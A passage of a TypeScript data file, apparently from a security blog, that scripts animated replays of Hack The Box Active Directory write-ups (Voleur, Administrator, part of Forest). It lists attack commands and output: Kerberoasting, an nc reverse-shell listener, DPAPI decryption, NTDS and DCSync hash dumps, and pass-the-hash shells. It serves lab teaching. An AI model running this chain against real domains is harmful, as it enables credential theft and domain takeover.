// El «ataque en directo» de cada write-up: la terminal se escribe sola y, a la vez, el mapa de la red va cayendo.
// La clave es el nombre del fichero del write-up; uno que no esté aquí sale sin el botón.
//
// Los comandos salen del write-up y las salidas, de sus capturas: recortadas si son largas, pero nunca inventadas. Lo
// que está tapado en la captura (contraseñas, hashes y flags) va como █████. Si no hay salida, no se pone.
// Los hechizos del blog en acción usan lo mismo y están en src/data/directos-blog.ts.
export type Texto = { es: string; en: string };

type Dibujo = 'ticket' | 'tabla' | 'diana' | 'terminal' | 'usuario' | 'candado' | 'llave' | 'disco' | 'almohadilla' | 'corona';

export interface NodoDirecto {
  nombre: Texto | string;
  // El dibujo de sus partículas (src/scripts/objetos.ts)
  objeto: Dibujo;
  // Columna y fila en el mapa (de 0 a 3), desde arriba a la izquierda
  en: [number, number];
  // Desde qué nodo se llega a él y cómo. Solo el primero, el atacante, va sin esto
  desde?: string;
  via?: Texto | string;
  // En qué se convierte al caer
  luego?: { nombre: Texto | string; objeto: Dibujo };
  // Dónde está hasta que cae, si no es su sitio
  parte?: [number, number];
}

export interface Entrada {
  // Una explicación, para lo que no se hace en la terminal
  nota?: Texto;
  // El comando y su prompt (└─$ si no se pone) y lo que responde. Una línea que empieza por » sale resaltada
  p?: string;
  c?: Texto | string;
  s?: string;
  // Al terminar: los nodos que se descubren y los que caen
  ve?: string[];
  cae?: string[];
  // Los que cambian de nombre, y a cuál, y los que se sacuden sin caer
  nombra?: Record<string, string>;
  falla?: string[];
  // Los que se borran
  quita?: string[];
  // Los nodos que encuadra la cámara mientras tanto, si no son los que van a caer
  mira?: string[];
  // La consulta SQL en grande, sobre el mapa
  consulta?: Consulta;
}

export interface Consulta {
  // Lo que escribe la aplicación, a los dos lados de lo que manda el usuario, que se escribe a la vez que el comando
  antes: string;
  entra: string;
  despues: string;
  // Qué le pasa: nada, se queda con una comilla sin cerrar o el resto pasa a ser un comentario
  efecto?: 'rompe' | 'comenta';
  // Lo que entiende la base de datos, y lo que devuelve
  lee: Texto;
  filas?: string[];
}

export interface PasoDirecto {
  nombre: Texto;
  texto: Texto;
  terminal: Entrada[];
}

export interface Directo {
  nodos: Record<string, NodoDirecto>;
  pasos: PasoDirecto[];
  // Lo que cierra la reproducción
  final: Texto;
  // Sin salidas en el write-up: se avisa de que solo están los comandos
  soloComandos?: boolean;
  // El mapa no se compromete, se descubre: se enciende en blanco y no en rojo
  descubre?: boolean;
}

export const IMPACKET = 'Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies\n';
const NMAP_DC = `53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl`;

export const directos: Record<string, Directo> = {
  voleur: {
    nodos: {
      kali: { nombre: { es: 'Atacante', en: 'Attacker' }, objeto: 'terminal', en: [0, 0] },
      ryan: { nombre: 'ryan.naylor', objeto: 'usuario', en: [1, 0.12], desde: 'kali', via: { es: 'Brecha asumida', en: 'Assumed breach' } },
      it: { nombre: { es: 'Recurso IT', en: 'IT share' }, objeto: 'disco', en: [2, -0.05], desde: 'ryan', via: 'Kerberos + SMB' },
      excel: { nombre: 'Access_Review.xlsx', objeto: 'tabla', en: [3, 0.1], desde: 'it', via: 'office2john' },
      iis: { nombre: 'svc_iis', objeto: 'usuario', en: [3.05, 1.12], desde: 'excel', via: { es: 'Contraseña', en: 'Password' } },
      ldap: { nombre: 'svc_ldap', objeto: 'usuario', en: [2, 1], desde: 'excel', via: { es: 'Contraseña', en: 'Password' } },
      winrm: { nombre: 'svc_winrm', objeto: 'usuario', en: [1, 1.1], desde: 'ldap', via: 'WriteSPN' },
      dc: { nombre: 'dc.voleur.htb', objeto: 'terminal', en: [0, 1], desde: 'winrm', via: 'WinRM' },
      todd: { nombre: 'todd.wolfe', objeto: 'usuario', en: [2, 2.05], desde: 'ldap', via: 'Restore_Users' },
      dpapi: { nombre: 'DPAPI', objeto: 'candado', en: [1, 2.12], desde: 'todd', via: 'Second-Line Support' },
      jeremy: { nombre: 'jeremy.combs', objeto: 'usuario', en: [0, 2], desde: 'dpapi', via: 'Credential Manager' },
      rsa: { nombre: 'id_rsa', objeto: 'llave', en: [0, 3], desde: 'jeremy', via: 'Third-Line Support' },
      backup: { nombre: 'svc_backup (Linux)', objeto: 'terminal', en: [1, 3.12], desde: 'rsa', via: 'SSH, 2222' },
      ntds: { nombre: 'ntds.dit', objeto: 'disco', en: [2, 3], desde: 'backup', via: '/mnt/c' },
      admin: { nombre: 'Administrator', objeto: 'corona', en: [3, 2.75], desde: 'ntds', via: 'Overpass-the-Hash' },
    },
    pasos: [
      {
        nombre: { es: 'Reconocimiento', en: 'Recon' },
        texto: {
          es: 'Se parte de unas credenciales de ryan.naylor. Los puertos dicen que el objetivo es un controlador de dominio, con un SSH fuera de lo común en el 2222.',
          en: 'We start with credentials for ryan.naylor. The ports say the target is a domain controller, with an unusual SSH on 2222.',
        },
        terminal: [
          {
            c: 'nmap -Pn -n -p- --min-rate 5000 -sS 10.129.4.56',
            s: `Nmap scan report for 10.129.4.56
Host is up (0.068s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE
${NMAP_DC}
»2222/tcp  open  EtherNetIP-1
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws`,
            ve: ['dc', 'ryan'],
          },
          {
            c: "nxc smb 10.129.4.56 -u ryan.naylor -p '█████'",
            s: `SMB  10.129.4.56  445  DC  [*] x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
»SMB  10.129.4.56  445  DC  [-] voleur.htb\\ryan.naylor:█████ STATUS_NOT_SUPPORTED`,
          },
          { nota: { es: 'NTLM está desactivado: habrá que entrar con Kerberos.', en: 'NTLM is disabled: we have to go in through Kerberos.' } },
        ],
      },
      {
        nombre: { es: 'Autenticación Kerberos', en: 'Kerberos authentication' },
        texto: {
          es: 'Se pide un ticket TGT con las mismas credenciales y, con él, se listan los recursos compartidos. IT se puede leer.',
          en: 'The same credentials get us a TGT and, with it, the list of shares. IT is readable.',
        },
        terminal: [
          { c: "impacket-getTGT voleur.htb/ryan.naylor:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in ryan.naylor.ccache` },
          { c: 'export KRB5CCNAME=ryan.naylor.ccache', cae: ['ryan'] },
          {
            c: 'nxc smb 10.129.4.56 -k --use-kcache --shares',
            s: `[+] VOLEUR.HTB\\ryan.naylor from ccache
[*] Enumerated shares
Share       Permissions   Remark
-----       -----------   ------
ADMIN$                    Remote Admin
C$                        Default share
Finance
HR
IPC$        READ          Remote IPC
»IT          READ
NETLOGON    READ          Logon server share
SYSVOL      READ          Logon server share`,
            ve: ['it'],
          },
          {
            c: 'impacket-smbclient -k -no-pass voleur.htb/ryan.naylor@DC.voleur.htb',
            s: `${IMPACKET}\nType help for list of commands`,
          },
          { p: '#', c: 'use IT' },
          { p: '#', c: 'cd First-Line Support' },
          { p: '#', c: 'ls', s: `drw-rw-rw-          0  Wed Jan 29 10:40:17 2025 .
drw-rw-rw-          0  Wed Jan 29 10:10:01 2025 ..
»-rw-rw-rw-      16896  Fri May 30 00:23:36 2025 Access_Review.xlsx` },
          { p: '#', c: 'mget *', s: '[*] Downloading Access_Review.xlsx', cae: ['it'], ve: ['excel'] },
        ],
      },
      {
        nombre: { es: 'Crackeo de Excel', en: 'Cracking an Excel file' },
        texto: {
          es: 'El Excel está protegido. Su contraseña se rompe sin conexión y dentro hay una revisión de accesos con las credenciales de dos cuentas de servicio.',
          en: 'The Excel file is protected. Its password is cracked offline, and inside is an access review with the credentials of two service accounts.',
        },
        terminal: [
          {
            c: 'office2john Access_Review.xlsx',
            s: 'Access_Review.xlsx:$office$*2013*100000*256*16*a80811402788c037b50df976864b33f5*500bd7e833dffaa28772a49e987be35b*7ec993c47ef39a61e86f8273536decc7d525691345004092482f9fd59cfa111c',
          },
          { c: 'john --show Access_Review.hash', s: 'Access_Review.xlsx:█████\n\n»1 password hash cracked, 0 left', cae: ['excel'], ve: ['ldap', 'iis', 'todd'] },
          { c: "impacket-getTGT voleur.htb/svc_iis:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in svc_iis.ccache`, cae: ['iis'] },
          { c: "impacket-getTGT voleur.htb/svc_ldap:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in svc_ldap.ccache`, cae: ['ldap'] },
        ],
      },
      {
        nombre: { es: 'Kerberoasting dirigido', en: 'Targeted Kerberoasting' },
        texto: {
          es: 'svc_ldap puede escribir el SPN de svc_winrm. Con eso la cuenta se vuelve «kerberoasteable», y su contraseña cae sin conexión.',
          en: 'svc_ldap can write the SPN of svc_winrm. That makes the account kerberoastable, and its password falls offline.',
        },
        terminal: [
          { nota: { es: 'BloodHound: svc_ldap tiene WriteSPN sobre svc_winrm.', en: 'BloodHound: svc_ldap has WriteSPN over svc_winrm.' }, ve: ['winrm'] },
          {
            c: 'python3 targetedKerberoast.py --request-user svc_winrm -o svc_winrm.hash --dc-host dc.voleur.htb -k --no-pass -d voleur.htb -u svc_ldap',
            s: `[*] Starting kerberoast attacks
[*] Attacking user (svc_winrm)
»[+] Writing hash to file for (svc_winrm)`,
          },
          { c: 'john --show svc_winrm.hash', s: '?:█████\n\n»1 password hash cracked, 1 left', cae: ['winrm'] },
        ],
      },
      {
        nombre: { es: 'WinRM', en: 'WinRM' },
        texto: {
          es: 'svc_winrm da acceso remoto: es la primera sesión dentro del controlador de dominio.',
          en: 'svc_winrm grants remote access: the first session inside the domain controller.',
        },
        terminal: [
          { c: "impacket-getTGT voleur.htb/svc_winrm:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in svc_winrm.ccache` },
          { c: 'evil-winrm -i dc.voleur.htb -r voleur.htb' },
          { p: '*Evil-WinRM* PS C:\\Users\\svc_winrm\\Documents>', c: 'whoami', s: '»voleur\\svc_winrm' },
          { p: '*Evil-WinRM* PS C:\\Users\\svc_winrm\\Documents>', c: 'hostname', s: 'DC', cae: ['dc'] },
          { p: '*Evil-WinRM* PS C:\\Users\\svc_winrm\\Desktop>', c: 'type user.txt', s: '█████' },
        ],
      },
      {
        nombre: { es: 'Restauración de usuario borrado', en: 'Deleted-user restore' },
        texto: {
          es: 'todd.wolfe ya no existía, pero su contraseña estaba en el Excel. svc_ldap está en Restore_Users y puede devolverlo al dominio.',
          en: 'todd.wolfe no longer existed, but the password was in the Excel file. svc_ldap is in Restore_Users and can bring the account back.',
        },
        terminal: [
          { nota: { es: 'Con RunasCs.exe se abre una sesión como svc_ldap.', en: 'RunasCs.exe opens a session as svc_ldap.' } },
          {
            c: 'nc -lvnp 6666',
            s: `listening on [any] 6666 ...
connect to [10.10.15.46] from (UNKNOWN) [10.129.4.56] 56448
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.`,
          },
          { p: 'PS C:\\Windows\\system32>', c: "Restore-ADObject -Identity '1c6b1deb-c372-4cbb-87b1-15031de169db'" },
          {
            p: 'PS C:\\Windows\\system32>',
            c: 'Get-ADUser todd.wolfe -Properties Enabled,memberOf | Format-List Name,Enabled,memberOf',
            s: `Name     : Todd Wolfe
»Enabled  : True
memberOf : {CN=Second-Line Technicians,DC=voleur,DC=htb, CN=Remote Management Users,CN=Builtin,DC=voleur,DC=htb}`,
          },
          { c: "impacket-getTGT voleur.htb/todd.wolfe:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in todd.wolfe.ccache`, cae: ['todd'] },
        ],
      },
      {
        nombre: { es: 'DPAPI', en: 'DPAPI' },
        texto: {
          es: 'En su carpeta queda una copia de su perfil, con credenciales guardadas. Su contraseña abre la masterkey y la masterkey, el secreto: la cuenta de jeremy.combs.',
          en: 'Its folder holds a copy of the profile, with saved credentials. The password opens the masterkey and the masterkey opens the secret: the jeremy.combs account.',
        },
        terminal: [
          { c: 'impacket-smbclient -k -no-pass voleur.htb/todd.wolfe@DC.voleur.htb', s: `${IMPACKET}\nType help for list of commands` },
          { p: '#', c: 'use IT' },
          { p: '#', c: 'ls', s: `drw-rw-rw-          0  Wed Jan 29 10:10:01 2025 .
drw-rw-rw-          0  Thu Jul 24 22:09:59 2025 ..
»drw-rw-rw-          0  Wed Jan 29 16:13:03 2025 Second-Line Support`, ve: ['dpapi'] },
          {
            c: "impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -sid S-1-5-21-3927696377-1337352550-2781715495-1110 -password '█████'",
            s: `${IMPACKET}
[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 08949382-134f-4c63-b93c-ce52efc0aa88
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

»Decrypted key with User Key (MD4 protected)
Decrypted key: █████`,
          },
          {
            c: "impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 -key '0x█████'",
            s: `${IMPACKET}
[CREDENTIAL]
LastWritten : 2025-01-29 12:55:19+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=Jezzas_Account
Description :
Unknown     :
»Username    : jeremy.combs
Unknown     : █████`,
            cae: ['dpapi'],
            ve: ['jeremy'],
          },
          { c: "impacket-getTGT voleur.htb/jeremy.combs:'█████' -dc-ip 10.129.4.56", s: `${IMPACKET}\n[*] Saving ticket in jeremy.combs.ccache`, cae: ['jeremy'] },
        ],
      },
      {
        nombre: { es: 'Clave SSH', en: 'SSH key' },
        texto: {
          es: 'jeremy.combs llega a Third-Line Support, donde hay una clave privada. Es la del Linux que asomaba en el puerto 2222, con el disco C: montado.',
          en: 'jeremy.combs reaches Third-Line Support, where a private key is waiting. It opens the Linux seen on port 2222, with the C: drive mounted.',
        },
        terminal: [
          { p: '#', c: 'use IT' },
          { p: '#', c: 'cd Third-Line Support' },
          { p: '#', c: 'ls', s: `drw-rw-rw-          0  Thu Jan 30 17:11:29 2025 .
drw-rw-rw-          0  Wed Jan 29 10:10:01 2025 ..
»-rw-rw-rw-       2602  Thu Jan 30 17:11:29 2025 id_rsa
-rw-rw-rw-        186  Thu Jan 30 17:07:35 2025 Note.txt.txt` },
          { p: '#', c: 'mget *', s: '[*] Downloading id_rsa\n[*] Downloading Note.txt.txt', ve: ['rsa'], cae: ['rsa'] },
          {
            c: 'cat Note.txt.txt',
            s: `Jeremy,

I've had enough of Windows Backup! I've part configured WSL to see if we can utilize any of the backup tools from Linux.

Please see what you can set up.

Thanks,

Admin`,
            ve: ['backup'],
          },
          { c: 'ssh -i id_rsa svc_backup@10.129.4.56 -p 2222', cae: ['backup'] },
          { p: 'svc_backup@DC:~$', c: 'sudo -l', s: `User svc_backup may run the following commands on DC:
    (ALL : ALL) ALL
»    (ALL) NOPASSWD: ALL` },
        ],
      },
      {
        nombre: { es: 'NTDS.dit sin conexión', en: 'Offline NTDS.dit' },
        texto: {
          es: 'En las copias de seguridad están la base de datos del dominio y la clave para abrirla. Se vuelca entera sin tocar el controlador de dominio.',
          en: 'The backups hold the domain database and the key to open it. It is dumped in full without touching the domain controller.',
        },
        terminal: [
          { p: 'root@DC:/mnt/c/IT/Third-Line Support/Backups#', c: 'ls', s: "'Active Directory'   registry" },
          { p: 'root@DC:/mnt/c/IT/Third-Line Support/Backups/Active Directory#', c: 'ls', s: '»ntds.dit  ntds.jfm' },
          { p: 'root@DC:/mnt/c/IT/Third-Line Support/Backups/registry#', c: 'ls', s: '»SECURITY  SYSTEM', ve: ['ntds'] },
          {
            c: 'impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL',
            s: `${IMPACKET}
[*] Target system bootKey: █████
[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: █████
»[*] Reading and decrypting hashes from ntds.dit
█████
[*] Cleaning up...`,
            cae: ['ntds'],
            ve: ['admin'],
          },
        ],
      },
      {
        nombre: { es: 'Overpass-the-Hash', en: 'Overpass-the-Hash' },
        texto: {
          es: 'Sin NTLM el hash no sirve para entrar directamente, pero sí para pedir un ticket de Administrator. Con él se ejecutan comandos en el controlador de dominio.',
          en: 'Without NTLM the hash cannot log in directly, but it can request a ticket for Administrator. With it, we run commands on the domain controller.',
        },
        terminal: [
          {
            c: 'impacket-getTGT voleur.htb/Administrator -dc-ip 10.129.4.56 -hashes aad3b435b51404eeaad3b435b51404ee:█████',
            s: `${IMPACKET}\n[*] Saving ticket in Administrator.ccache`,
          },
          {
            c: 'impacket-wmiexec -k -no-pass voleur.htb/Administrator@dc.voleur.htb',
            s: `${IMPACKET}
[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands`,
          },
          { p: 'C:\\>', c: 'whoami', s: '»voleur\\administrator', cae: ['admin'] },
          { p: 'C:\\Users\\Administrator\\Desktop>', c: 'type root.txt', s: '█████' },
        ],
      },
    ],
    final: { es: 'Dominio comprometido', en: 'Domain compromised' },
  },

  administrator: {
    nodos: {
      kali: { nombre: { es: 'Atacante', en: 'Attacker' }, objeto: 'terminal', en: [0, 0] },
      olivia: { nombre: 'olivia', objeto: 'usuario', en: [1, 0.12], desde: 'kali', via: { es: 'Brecha asumida', en: 'Assumed breach' } },
      michael: { nombre: 'michael', objeto: 'usuario', en: [2, -0.05], desde: 'olivia', via: 'GenericAll' },
      benjamin: { nombre: 'benjamin', objeto: 'usuario', en: [3, 0.1], desde: 'michael', via: 'ForceChangePassword' },
      ftp: { nombre: 'FTP', objeto: 'disco', en: [3, 1.1], desde: 'benjamin', via: 'Share Moderators' },
      psafe: { nombre: 'Backup.psafe3', objeto: 'candado', en: [2, 1], desde: 'ftp', via: 'pwsafe2john' },
      alexander: { nombre: 'alexander', objeto: 'usuario', en: [1, 1.05], desde: 'psafe', via: { es: 'No válida', en: 'Not valid' } },
      emma: { nombre: 'emma', objeto: 'usuario', en: [3, 2.05], desde: 'psafe', via: { es: 'No válida', en: 'Not valid' } },
      emily: { nombre: 'emily', objeto: 'usuario', en: [2, 2.1], desde: 'psafe', via: { es: 'Contraseña', en: 'Password' } },
      ethan: { nombre: 'ethan', objeto: 'usuario', en: [1, 2], desde: 'emily', via: 'GenericWrite' },
      dominio: { nombre: 'administrator.htb', objeto: 'diana', en: [0, 2.1], desde: 'ethan', via: 'DCSync' },
      admin: { nombre: 'Administrator', objeto: 'corona', en: [1, 3.05], desde: 'dominio', via: 'Overpass-the-Hash' },
    },
    pasos: [
      {
        nombre: { es: 'Brecha asumida', en: 'Assumed breach' },
        texto: {
          es: 'Se parte de las credenciales de olivia. El objetivo es un controlador de dominio que, además, tiene un FTP abierto.',
          en: 'We start with the credentials for olivia. The target is a domain controller that also has an open FTP.',
        },
        terminal: [
          {
            c: 'nmap -Pn -n -p- --min-rate 5000 -sS 10.129.5.198',
            s: `Nmap scan report for 10.129.5.198
Host is up (0.053s latency).
Not shown: 65509 closed tcp ports (reset)
PORT      STATE SERVICE
»21/tcp    open  ftp
${NMAP_DC}
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws`,
            ve: ['ftp', 'olivia', 'dominio'],
          },
          {
            c: "nxc smb 10.129.5.198 -u olivia -p '█████'",
            s: `SMB  10.129.5.198  445  DC  [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
»SMB  10.129.5.198  445  DC  [+] administrator.htb\\olivia:█████`,
            cae: ['olivia'],
          },
          { nota: { es: 'El FTP no deja entrar ni a olivia ni como anónimo. Toca BloodHound.', en: 'FTP rejects both olivia and anonymous access. Time for BloodHound.' } },
        ],
      },
      {
        nombre: { es: 'GenericAll', en: 'GenericAll' },
        texto: {
          es: 'olivia tiene control total sobre michael, así que puede cambiarle la contraseña sin saber la anterior.',
          en: 'olivia has full control over michael, which is enough to change the password without knowing the old one.',
        },
        terminal: [
          { nota: { es: 'BloodHound: olivia tiene GenericAll sobre michael.', en: 'BloodHound: olivia has GenericAll over michael.' }, ve: ['michael'] },
          { c: "net rpc password michael 'newpassword1234!' -U administrator.htb/olivia -S 10.129.5.198", s: 'Password for [ADMINISTRATOR.HTB\\olivia]:' },
          {
            c: "nxc smb 10.129.5.198 -u michael -p 'newpassword1234!'",
            s: '»SMB  10.129.5.198  445  DC  [+] administrator.htb\\michael:newpassword1234!',
            cae: ['michael'],
          },
        ],
      },
      {
        nombre: { es: 'ForceChangePassword', en: 'ForceChangePassword' },
        texto: {
          es: 'La misma jugada, un eslabón más allá: michael puede cambiar la contraseña de benjamin.',
          en: 'The same move, one link further: michael can change the password of benjamin.',
        },
        terminal: [
          { nota: { es: 'BloodHound: michael tiene ForceChangePassword sobre benjamin.', en: 'BloodHound: michael has ForceChangePassword over benjamin.' }, ve: ['benjamin'] },
          { c: "net rpc password benjamin 'newpassword1234!' -U administrator.htb/michael -S 10.129.5.198", s: 'Password for [ADMINISTRATOR.HTB\\michael]:' },
          {
            c: "nxc smb 10.129.5.198 -u benjamin -p 'newpassword1234!'",
            s: '»SMB  10.129.5.198  445  DC  [+] administrator.htb\\benjamin:newpassword1234!',
            cae: ['benjamin'],
          },
        ],
      },
      {
        nombre: { es: 'FTP y Password Safe', en: 'FTP and Password Safe' },
        texto: {
          es: 'benjamin está en Share Moderators, y a él sí le abre el FTP. Dentro hay un gestor de contraseñas, y su clave maestra se rompe sin conexión.',
          en: 'benjamin is in Share Moderators, and FTP does open for that account. Inside is a password manager, and its master password is cracked offline.',
        },
        terminal: [
          {
            c: "ftp ftp://benjamin:'newpassword1234!'@10.129.5.198",
            s: `Connected to 10.129.5.198.
220 Microsoft FTP Service
331 Password required
»230 User logged in.
Remote system type is Windows_NT.
200 Type set to I.`,
            cae: ['ftp'],
          },
          { p: 'ftp>', c: 'dir', s: `125 Data connection already open; Transfer starting.
»10-05-24  08:13AM                  952 Backup.psafe3
226 Transfer complete.`, ve: ['psafe'] },
          { p: 'ftp>', c: 'get Backup.psafe3', s: `local: Backup.psafe3 remote: Backup.psafe3
226 Transfer complete.
952 bytes received in 00:00 (13.21 KiB/s)` },
          { c: 'pwsafe2john Backup.psafe3 > backup.hash' },
          {
            c: 'john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash',
            s: `Using default input encoding: UTF-8
Loaded 1 password hash (pwsafe, Password Safe [SHA256 256/256 AVX2 8x])
Cost 1 (iteration count) is 2048 for all loaded hashes
Will run 14 OpenMP threads
»█████            (Backu)
Session completed.`,
            cae: ['psafe'],
            ve: ['alexander', 'emily', 'emma'],
          },
          { nota: { es: 'Dentro hay tres credenciales: alexander, emily y emma. Solo vale la de emily.', en: 'It holds three credentials: alexander, emily and emma. Only the one for emily works.' } },
          { c: "nxc smb 10.129.5.198 -u alexander -p '█████'", s: 'SMB  10.129.5.198  445  DC  [-] administrator.htb\\alexander:█████' },
          { c: "nxc smb 10.129.5.198 -u emily -p '█████'", s: '»SMB  10.129.5.198  445  DC  [+] administrator.htb\\emily:█████', cae: ['emily'] },
          { c: "nxc smb 10.129.5.198 -u emma -p '█████'", s: 'SMB  10.129.5.198  445  DC  [-] administrator.htb\\emma:█████' },
        ],
      },
      {
        nombre: { es: 'Kerberoasting dirigido', en: 'Targeted Kerberoasting' },
        texto: {
          es: 'emily puede escribir en la cuenta de ethan. Se le pone un SPN, se pide su ticket y la contraseña sale con un diccionario.',
          en: 'emily can write to the ethan account. We give it an SPN, request its ticket, and a wordlist gives up the password.',
        },
        terminal: [
          { nota: { es: 'BloodHound: emily tiene GenericWrite sobre ethan.', en: 'BloodHound: emily has GenericWrite over ethan.' }, ve: ['ethan'] },
          {
            c: 'python3 targetedKerberoast.py --request-user ethan -o ethan.hash --dc-host dc.administrator.htb -k --no-pass -d administrator.htb -u emily',
            s: `[*] Starting kerberoast attacks
[*] Attacking user (ethan)
»[+] Writing hash to file for (ethan)`,
          },
          {
            c: 'john --wordlist=/usr/share/wordlists/rockyou.txt ethan.hash',
            s: `Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 14 OpenMP threads
»█████
Session completed.`,
            cae: ['ethan'],
          },
        ],
      },
      {
        nombre: { es: 'DCSync', en: 'DCSync' },
        texto: {
          es: 'ethan tiene permiso para replicar el dominio: le pide todos los hashes al controlador, y el del administrador abre la última puerta.',
          en: 'ethan is allowed to replicate the domain: the controller hands over every hash, and the administrator one opens the last door.',
        },
        terminal: [
          {
            c: "impacket-secretsdump administrator.htb/ethan:'█████'@10.129.5.198",
            s: `${IMPACKET}
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
»[*] Using the DRSUAPI method to get NTDS.DIT secrets
█████`,
            cae: ['dominio'],
            ve: ['admin'],
          },
          {
            c: 'impacket-getTGT -hashes aad3b435b51404eeaad3b435b51404ee:█████ -dc-ip 10.129.5.198 administrator.htb/administrator',
            s: `${IMPACKET}\n[*] Saving ticket in administrator.ccache`,
          },
          {
            c: 'evil-winrm -r administrator.htb -i dc.administrator.htb',
            s: `Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

»Info: Connection successful`,
            cae: ['admin'],
          },
          { p: '*Evil-WinRM* PS C:\\Users\\ADministrator\\Desktop>', c: 'type root.txt', s: '█████' },
        ],
      },
    ],
    final: { es: 'Dominio comprometido', en: 'Domain compromised' },
  },

  forest: {
    soloComandos: true,
    nodos: {
      kali: { nombre: { es: 'Atacante', en: 'Attacker' }, objeto: 'terminal', en: [0, 0] },
      dc: { nombre: '10.10.10.161', objeto: 'diana', en: [1, 0.12], desde: 'kali', via: 'nmap' },
      usuarios: { nombre: { es: 'Usuarios de htb.local', en: 'htb.local users' }, objeto: 'tabla', en: [2, -0.05], desde: 'dc', via: { es: 'Sesión nula RPC', en: 'RPC null session' } },
      alfresco: { nombre: 'svc-alfresco', objeto: 'usuario', en: [3, 0.1], desde: 'usuarios', via: 'AS-REP Roasting' },
      sesion: { nombre: { es: 'Sesión en el DC', en: 'Session on the DC' }, objeto: 'terminal', en: [3, 1.1], desde: 'alfresco', via: 'WinRM' },
      grupo: { nombre: 'Exchange Windows Permissions', objeto: 'usuario', en: [2, 1], desde: 'sesion', via: { es: 'Miembro indirecto', en: 'Indirect member' } },
      dominio: { nombre: 'htb.local', objeto: 'disco', en: [1, 1.1], desde: 'grupo', via: 'WriteDacl' },
      admin: { nombre: 'Administrator', objeto: 'almohadilla', en: [0, 1], desde: 'dominio', via: 'DCSync' },
      system: { nombre: 'NT AUTHORITY\\SYSTEM', objeto: 'corona', en: [0.6, 2.05], desde: 'admin', via: 'Pass-the-Hash' },
    },
    pasos: [
      {
        nombre: { es: 'Sesión nula RPC', en: 'RPC null session' },
        texto: {
          es: 'El objetivo es un controlador de dominio que responde a conexiones anónimas. Eso basta para sacar la lista de usuarios.',
          en: 'The target is a domain controller that answers anonymous connections. That is enough to get the list of users.',
        },
        terminal: [
          { c: 'nmap -p- --open -sS --min-rate 5000 -n -Pn 10.10.10.161', ve: ['dc'] },
          { nota: { es: 'Puertos típicos de un controlador de dominio: DNS, Kerberos, SMB y LDAP.', en: 'The usual ports of a domain controller: DNS, Kerberos, SMB and LDAP.' }, cae: ['dc'], ve: ['usuarios'] },
          { nota: { es: 'Con una sesión nula en rpcclient sale la lista de usuarios de htb.local.', en: 'A null session with rpcclient gives the list of users in htb.local.' }, cae: ['usuarios'] },
        ],
      },
      {
        nombre: { es: 'AS-REP Roasting', en: 'AS-REP Roasting' },
        texto: {
          es: 'svc-alfresco no exige preautenticación de Kerberos, así que cualquiera puede pedir su hash.',
          en: 'svc-alfresco does not require Kerberos preauthentication, so anyone can ask for its hash.',
        },
        terminal: [
          { c: 'GetNPUsers.py htb.local/ -usersfile users.txt -format hashcat -outputfile hashes.txt -dc-ip 10.10.10.161', ve: ['alfresco'] },
          { nota: { es: 'Sale el hash de svc-alfresco, y Hashcat lo rompe.', en: 'Out comes the hash of svc-alfresco, and Hashcat cracks it.' }, cae: ['alfresco'] },
        ],
      },
      {
        nombre: { es: 'WinRM', en: 'WinRM' },
        texto: { es: 'Con esa contraseña se entra en el sistema por WinRM.', en: 'That password gets us into the system over WinRM.' },
        terminal: [
          { nota: { es: 'Acceso por WinRM como svc-alfresco.', en: 'Access over WinRM as svc-alfresco.' }, ve: ['sesion'], cae: ['sesion'] },
          { nota: { es: 'Se sube SharpHound.exe y se analiza el dominio con BloodHound.', en: 'SharpHound.exe is uploaded and the domain is analyzed with BloodHound.' }, ve: ['grupo', 'dominio'] },
        ],
      },
      {
        nombre: { es: 'WriteDacl', en: 'WriteDacl' },
        texto: {
          es: 'La cuenta pertenece, de forma indirecta, a un grupo que puede cambiar los permisos del dominio. Se da a sí misma el de replicarlo.',
          en: 'The account is an indirect member of a group that can change the permissions of the domain. It grants itself the right to replicate it.',
        },
        terminal: [
